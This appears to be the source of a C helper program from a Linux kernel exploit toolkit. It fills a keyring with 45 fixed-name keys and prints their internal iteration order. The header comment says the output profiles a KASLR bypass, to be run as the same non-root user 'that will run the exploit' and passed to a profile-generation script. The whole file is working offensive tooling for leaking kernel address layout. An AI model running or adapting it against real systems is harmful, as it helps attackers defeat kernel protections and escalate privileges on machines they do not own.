/*
 * order_dump - read back the assoc_array iteration order of the 45 keyring
 * fingerprint keys used by the published assoc_array KASLR resolver.
 *
 * The order is a function of the key_type_user and default_domain_tag
 * addresses, so it changes when a kernel is rebuilt with a different config.
 * Run this as the same non-root uid that will run the exploit, then feed the
 * printed order to scripts/gen_profile.py.
 */
#define _GNU_SOURCE
#include <errno.h>
#include <linux/keyctl.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/syscall.h>
#include <unistd.h>

typedef int32_t key_serial_t;

#define KEY_COUNT 45

static const char *descriptions[KEY_COUNT] = {
    "ieqh52", "4yng5b", "y1a2ro", "gubbb8", "ayn1b7", "o259ow", "oo3sb0",
    "9glshv", "616mts", "56zc4p", "z0lx9x", "f26gk7", "zx5b4c", "tzkk6o",
    "am89oz", "6ww3r9", "ay6i79", "n1d4x9", "m605w0", "wa88v3", "bol9lf",
    "9qcefb", "2arprh", "lwsekk", "q7krs3", "u54hbt", "yv0mqg", "q6n1bo",
    "bzjck2", "618o72", "o7bzu1", "dtindt", "eettk0", "qia9cn", "3k6cym",
    "wgn1m5", "gys65b", "uzsbkm", "uiv1nr", "gy9w85", "8pecfi", "kk8nrv",
    "6qxvvh", "sp5i9g", "uc0eyj",
};

static long add_key_raw(const char *type, const char *desc, const void *payload,
                        size_t plen, key_serial_t ring)
{
    return syscall(SYS_add_key, type, desc, payload, plen, ring);
}

static long keyctl_raw(unsigned long cmd, unsigned long a2, unsigned long a3,
                       unsigned long a4, unsigned long a5)
{
    return syscall(SYS_keyctl, cmd, a2, a3, a4, a5);
}

int main(void)
{
    key_serial_t serials[KEY_COUNT];
    key_serial_t values[KEY_COUNT + 8];
    unsigned char seen[KEY_COUNT] = {0};
    char ring_desc[64];
    long ring, needed, got;
    int i, j;

    printf("uid=%d euid=%d\n", (int)getuid(), (int)geteuid());
    snprintf(ring_desc, sizeof(ring_desc), "order-dump-%ld", (long)getpid());
    ring = add_key_raw("keyring", ring_desc, NULL, 0,
                       KEY_SPEC_PROCESS_KEYRING);
    if (ring < 0) {
        perror("add_key(keyring)");
        return 1;
    }
    for (i = 0; i < KEY_COUNT; i++) {
        long serial = add_key_raw("user", descriptions[i], "x", 1,
                                  (key_serial_t)ring);
        if (serial < 0) {
            perror("add_key(user)");
            return 1;
        }
        serials[i] = (key_serial_t)serial;
    }

    needed = keyctl_raw(KEYCTL_READ, (unsigned long)ring, 0, 0, 0);
    if (needed != (long)(KEY_COUNT * sizeof(key_serial_t))) {
        fprintf(stderr, "KEYCTL_READ size: %ld (want %zu)\n", needed,
                KEY_COUNT * sizeof(key_serial_t));
        return 1;
    }
    got = keyctl_raw(KEYCTL_READ, (unsigned long)ring,
                     (unsigned long)values, sizeof(values), 0);
    if (got != needed) {
        fprintf(stderr, "KEYCTL_READ: %ld (want %ld)\n", got, needed);
        return 1;
    }

    printf("ORDER");
    for (i = 0; i < KEY_COUNT; i++) {
        for (j = 0; j < KEY_COUNT; j++)
            if (values[i] == serials[j])
                break;
        if (j == KEY_COUNT || seen[j]) {
            fprintf(stderr, "unknown/duplicate serial at %d\n", i);
            return 1;
        }
        seen[j] = 1;
        printf(" %d", j);
    }
    printf("\n");

    (void)keyctl_raw(KEYCTL_CLEAR, (unsigned long)ring, 0, 0, 0);
    (void)keyctl_raw(KEYCTL_UNLINK, (unsigned long)ring,
                     (unsigned long)KEY_SPEC_PROCESS_KEYRING, 0, 0);
    return 0;
}
